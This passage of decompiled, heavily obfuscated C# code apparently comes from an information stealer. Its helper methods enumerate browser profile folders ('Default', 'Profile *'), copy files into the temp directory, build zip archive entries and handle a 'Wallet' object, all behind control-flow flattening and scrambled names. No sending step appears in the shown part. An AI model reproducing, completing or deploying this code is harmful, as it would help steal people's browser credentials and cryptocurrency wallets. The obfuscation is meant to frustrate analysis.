		catch (Exception)
		{
		}
	}

	private static string[] VfhNEWQItA(string P_0)
	{
		int num = 1;
		int num2 = num;
		List<string> list = default(List<string>);
		while (true)
		{
			switch (num2)
			{
			case 1:
				list = new List<string> { "Default" };
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_bce4b204c5eb439e85306ab3613964ca == 0)
				{
					num2 = 0;
				}
				continue;
			}
			try
			{
				string[] array = (string[])UKsKQ6pEsYm9V97alXK(P_0, "Profile *", SearchOption.TopDirectoryOnly);
				int num3 = 0;
				int num4 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ad4d9c642ee548ff974c9e2ab1955dc1 == 0)
				{
					num4 = 0;
				}
				while (true)
				{
					switch (num4)
					{
					default:
						if (num3 < array.Length)
						{
							break;
						}
						goto end_IL_004b;
					case 1:
						break;
					}
					string text = array[num3];
					list.Add((string)KnhsTVpCGI7MbHWwNvr(text));
					num3++;
					num4 = 2;
					continue;
					end_IL_004b:
					break;
				}
			}
			catch (Exception)
			{
			}
			return list.ToArray();
		}
	}

	internal static object yDYLhUp36Owv6V1EpPY()
	{
		return Path.GetTempPath();
	}

	internal static object CsrMY3pr1xis5ntWB8U(object P_0, object P_1)
	{
		return Path.Combine((string)P_0, (string)P_1);
	}

	internal static bool D9C1jCp0mmViOXlnRd5(object P_0, object P_1)
	{
		return ((string)P_0).Contains((string)P_1);
	}

	internal static bool WSiKjZpo5jOm2in2MQX(object P_0)
	{
		return Directory.Exists((string?)P_0);
	}

	internal static bool wIHoEspqoadol3c0sv2(object P_0, object P_1)
	{
		return (string?)P_0 == (string?)P_1;
	}

	internal static object o3VQpYpkwxUodNqYrik(object P_0, object P_1, SearchOption P_2)
	{
		return Directory.GetFiles((string)P_0, (string)P_1, P_2);
	}

	internal static int Why4sCpPZp5tDXQDBU4(object P_0)
	{
		return ((string)P_0).Length;
	}

	internal static object HO3qPHpVfUKiiOAin3t(object P_0, object P_1)
	{
		return ((ZipArchive)P_0).CreateEntry((string)P_1);
	}

	internal static void HfoKckpexvdYKFmWSUW(object P_0)
	{
		((IDisposable)P_0).Dispose();
	}

	internal static bool f4mnKxpY8SS7Vo9PWrc()
	{
		return mmmCUGpjyZlY8n21JOi == null;
	}

	internal static Wallet jLGpkHpfVk00QDjtHds()
	{
		return mmmCUGpjyZlY8n21JOi;
	}

	internal static void v3gT9NpwL86K6X5E2Mx(object P_0, object P_1, bool P_2)
	{
		File.Copy((string)P_0, (string)P_1, P_2);
	}

	internal static object s09hGspWDcBTPuy4CPG(object P_0, int P_1)
	{
		return ((string)P_0).Substring(P_1);
	}

	internal static object ILXnmMpDM1xebcVkUAW(object P_0)
	{
		return Directory.CreateDirectory((string)P_0);
	}

	internal static void vggeZdpdhixsES0mDuO(object P_0, object P_1, bool P_2)
	{
		dDgNWWKDiB((string)P_0, (string)P_1, P_2);
	}

	internal static object UKsKQ6pEsYm9V97alXK(object P_0, object P_1, SearchOption P_2)
	{
		return Directory.GetDirectories((string)P_0, (string)P_1, P_2);
	}

	internal static object KnhsTVpCGI7MbHWwNvr(object P_0)
	{
		return Path.GetFileName((string?)P_0);
	}
}
